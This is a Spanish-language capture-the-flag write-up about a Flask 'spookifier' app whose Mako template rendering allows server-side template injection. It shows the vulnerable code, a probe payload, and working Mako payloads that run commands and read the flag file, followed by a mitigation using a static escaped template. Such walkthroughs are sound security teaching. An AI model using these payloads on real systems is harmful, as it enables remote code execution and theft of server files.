
### Descripción del Reto

Existe una nueva tendencia relacionada con una aplicación que genera nombres “espeluznantes” para los usuarios. Sin embargo, los usuarios descubrieron después que sus nombres reales también estaban siendo modificados, causando problemas en su vida personal.
Nuestro objetivo es analizar y comprometer esta aplicación.

---

## Análisis Inicial

Comenzamos descargando los archivos proporcionados:

```python
❯ tree

 .
├──  build-docker.sh
├──  challenge
│   ├──  application
│   │   ├──  __pycache__
│   │   │   └──  main.cpython-313.pyc
│   │   ├──  blueprints
│   │   │   ├──  __pycache__
│   │   │   │   └──  routes.cpython-313.pyc
│   │   │   └──  routes.py
│   │   ├──  main.py
│   │   ├──  static
│   │   │   ├──  css
│   │   │   │   ├──  index.css
│   │   │   │   └──  nes.css
│   │   │   └──  images
│   │   │       └──  vamp.png
│   │   ├──  templates
│   │   │   └──  index.html
│   │   └──  util.py
│   └──  run.py
├──  config
│   └── 󱁻 supervisord.conf
├──  Dockerfile
└──  flag.txt
```

La estructura del proyecto revela que se trata de una **aplicación web en Python (Flask)** ejecutándose dentro de un contenedor Docker.

Al revisar el `Dockerfile`, observamos las versiones de las librerías en uso:

```bash
RUN pip install Flask==2.0.0 mako flask_mako Werkzeug==2.0.0
```

Se sabe que la librería **Mako** ha tenido vulnerabilidades de seguridad en el pasado y, cuando se usa incorrectamente, puede ser vulnerable a **Server-Side Template Injection (SSTI)**.

---

## Identificando la Vulnerabilidad SSTI

Al enumerar el código fuente, identificamos el punto vulnerable en el archivo `util.py`:

```bash
cat challenge/application/util.py
```

Código relevante:

```python
from mako.template import Template

def generate_render(converted_fonts):
    result = '''
        <tr>
            <td>{0}</td>
        </tr>
        <tr>
            <td>{1}</td>
        </tr>
        <tr>
            <td>{2}</td>
        </tr>
        <tr>
            <td>{3}</td>
        </tr>
    '''.format(*converted_fonts)

    return Template(result).render()
```

El problema se encuentra en la función `generate_render`.
Aquí, la plantilla se construye dinámicamente usando `.format()` con datos controlados por el usuario, y luego se pasa directamente a `Template(...).render()`.

Esto significa que si la entrada del usuario contiene expresiones como `${...}`, **Mako las interpretará como código**, permitiendo la ejecución arbitraria de código.

Además, la fuente de entrada `font4` permite caracteres especiales como `$`, `{}`, `(`, `)`, `'`, `"`, lo cual simplifica considerablemente la explotación.

---

## Explotación

Al visitar la aplicación web, se nos pide ingresar un nombre.
Para confirmar la vulnerabilidad SSTI, enviamos el siguiente payload de prueba:

```text
${7*7}
```

<img src="/budahacksecurity/uploads/md_images/spookifier/spooki.png" style="max-width:100%; border-radius:8px;">

Resultado:

<img src="/budahacksecurity/uploads/md_images/spookifier/spooki2.png" style="max-width:100%; border-radius:8px;">

La aplicación devuelve el valor `49`, confirmando que las expresiones se están evaluando del lado del servidor.

Esto confirma la presencia de **Server-Side Template Injection**.

---

## Ejecución Remota de Comandos (RCE)

A continuación, aprovechamos un payload de **PayloadsAllTheThings** para lograr ejecución remota de comandos:

```mako
<% import os; x=os.popen('whoami').read() %> ${x}
```

La salida confirma que el comando se ejecuta en el servidor.

<img src="/budahacksecurity/uploads/md_images/spookifier/spooki3.png" style="max-width:100%; border-radius:8px;">

Finalmente, usamos el siguiente payload para leer la flag:

```mako
<% import os; x=os.popen('cat /flag.txt').read() %> ${x}
```

Con esto, obtenemos exitosamente la flag del reto.

---

## Mitigación

La regla principal para prevenir este tipo de vulnerabilidad es **nunca construir plantillas dinámicamente usando entrada del usuario dentro del código fuente de la plantilla**.

El enfoque correcto es usar una plantilla estática y pasar los valores del usuario como variables, aplicando el escapado HTML adecuado:

```python
from mako.template import Template

TEMPLATE = Template("""
<tr><td>${f1 | h}</td></tr>
<tr><td>${f2 | h}</td></tr>
<tr><td>${f3 | h}</td></tr>
<tr><td>${f4 | h}</td></tr>
""")

def generate_render(converted_fonts):
    f1, f2, f3, f4 = converted_fonts
    return TEMPLATE.render(f1=f1, f2=f2, f3=f3, f4=f4)
```

* La plantilla es **estática**
* El filtro `| h` aplica **escapado HTML**
* Esto previene ataques de **SSTI y XSS**

---

### Prueba de la Mitigación

En el siguiente video, podemos observar que los payloads de SSTI y XSS que antes eran ejecutados por la aplicación ahora se renderizan estrictamente como texto plano.
Al comparar la versión vulnerable de la aplicación con la versión mitigada, confirmamos que ambas vulnerabilidades, SSTI y XSS, han sido mitigadas exitosamente.

<video controls width="100%" preload="metadata">
  <source src="uploads/md_images/spookifier/spoo.mp4" type="video/mp4">
  Tu navegador no soporta video MP4.
</video>

---

## Conclusión

El uso indebido del motor de plantillas Mako permitió la inyección de código del lado del servidor, provocando ejecución remota de comandos y la divulgación de archivos sensibles.
Este reto resalta la importancia de manejar las plantillas de forma segura y nunca renderizar entradas controladas por el usuario sin la validación y el escapado adecuados.
